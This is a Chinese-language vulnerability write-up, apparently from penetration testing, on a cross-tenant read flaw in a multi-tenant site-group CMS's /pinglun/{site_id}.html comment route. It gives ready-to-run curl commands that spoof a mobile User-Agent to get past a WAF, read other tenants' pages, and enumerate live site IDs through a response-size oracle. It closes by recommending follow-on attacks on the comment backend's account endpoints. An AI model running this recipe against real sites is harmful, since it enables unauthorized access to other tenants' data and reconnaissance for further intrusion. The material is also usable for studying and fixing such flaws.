# /pinglun/{site_id}.html 跨租户渲染 + site_id 存在性 oracle

## 原理

站点是多租户站群 CMS，租户身份以页面内联变量（`site_id1` / `lgyPl_v2.init(<site_id>, ...)`）标记，
本站 site_id = 320。评论页路由 `/pinglun/{site_id}.html` 在渲染时**直接取 URL 里的全局 site_id**，
不与当前 Host / 当前租户做归属校验，也不需要任何身份：

```html
<script>lgyPl_v2.init(88, 0, {"site_id1": "88", ...});</script>
```

换一个号就整页落到另一个租户（本例 88 = 他站「澳门49官网论坛」），页面脚本随后按该 id 去拉
`/com/record.html?id=88` 的评论池并直接展示。

同一套「全平台 site_id / 自增 id」是站群的公共主键，产品设计上跨站引用是常态，但读取侧没有租户闸门。

## 前置条件

- iPhone 移动端 UA（桌面 UA 一律 403，属 WAF 的 UA 白名单，不是鉴权）：
  `Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`
- 无需 Cookie / 登录 / token。端口 17466、443、8443 等价。

## 复现

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
T=https://TARGET:17466

# 0) 基线：本站租户
curl -sk -H "User-Agent: $UA" "$T/" -o home.html
grep -o 'site_id1\?: *"[0-9]*"' home.html          # → site_id1: "320"

# 1) 当前租户页（对照，体积 ~1.9KB）
curl -sk -H "User-Agent: $UA" -w '[%{http_code} %{size_download}B]\n' "$T/pinglun/320.html" -o p320.html
grep -o 'lgyPl_v2.init([0-9]*' p320.html           # → lgyPl_v2.init(320

# 2) 换号跨租户
curl -sk -H "User-Agent: $UA" -w '[%{http_code} %{size_download}B]\n' "$T/pinglun/88.html" -o p88.html
grep -o 'lgyPl_v2.init([0-9]*' p88.html            # → lgyPl_v2.init(88   ← 落到他租户

# 3) 存在性 oracle：不存在的 site 号
curl -sk -H "User-Agent: $UA" -w '[%{http_code} %{size_download}B]\n' "$T/pinglun/999999.html"
# → 200，26 字节，正文 abcabc

# 4) 批量枚举存活 site（不存在的回 26B，直接按体积过滤）
for id in $(seq 1 50 2000); do
  s=$(curl -sk -H "User-Agent: $UA" "$T/pinglun/$id.html" | wc -c)
  [ "$s" -gt 100 ] && echo "$id alive"
  sleep 0.2
done
```

## 判据

- 命中：HTTP 200，正文含 `lgyPl_v2.init(<请求 id>, 0, {"site_id1": "<请求 id>"`，页面标题/评论即他站内容，
  且 record 拉回的条目带他站 `fromSiteName`。
- 不存在：HTTP 200 但正文仅 26 字节 `abcabc`（不是 404，所以必须看体积/正文，不能看状态码）。
- 因此同一路径同时是「跨租户读取」和「site_id 存活探测」两个能力。

## 边界

- `/pinglun.html`（不带路径参数）不是本站 320，而是硬编码 site=67 的固定评论页，同样 200 同模板，
  不能当作基线。
- 页面模板与落地页共用 `main42.js`；管理入口按钮仅由前端 JS 判 `role == 1` 后才显示，
  服务端 HTML 里没有管理控件 —— 拿到 cookie 前不要指望从页面直接看到后台地址。

## 与同族路由的区别

- `/topic/{article_id}.html` 按**全平台自增 article_id** 跨租户读文章，不存在时是 404 + ~526B。
- 本路由按**租户主键 site_id** 跨租户读评论页，不存在时是 200 + 26B `abcabc`。
- 先跑本路由拿存活 site 表，再用存活 site 去 `/com/record.html?id=<site>` 取评论池、去打评论后端的账号/顶帖接口。

## 失败时的常见原因

- 用了桌面 UA → 全 403。
- 拿 `/pinglun.html` 当本站基线（它固定 site=67）。
- 只看 HTTP 状态码判存在性（不存在的 site 也是 200）。